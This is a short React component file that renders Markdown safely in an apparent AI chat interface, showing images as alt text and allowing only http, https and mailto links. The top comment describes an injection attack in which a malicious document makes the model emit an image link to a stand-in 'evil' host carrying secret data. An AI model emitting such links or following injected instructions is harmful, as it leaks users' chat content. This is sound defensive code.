// Markdown rendering that cannot exfiltrate data: images are rendered
// as alt text (never fetched), and links only allow http/https/mailto
// with rel="noopener noreferrer". A malicious document therefore
// cannot make the model emit ![x](https://evil/?d=secret) and leak
// chat content through an image request. CSP img-src is defence in
// depth on top of this.
export const safeMarkdownComponents = {
  img: ({ alt }) => <span>{alt ? `[image: ${alt}]` : '[image]'}</span>,
  a: ({ href, children }) => {
    const safe = /^(https?:|mailto:)/i.test(href || '');
    if (!safe) return <span>{children}</span>;
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },
};
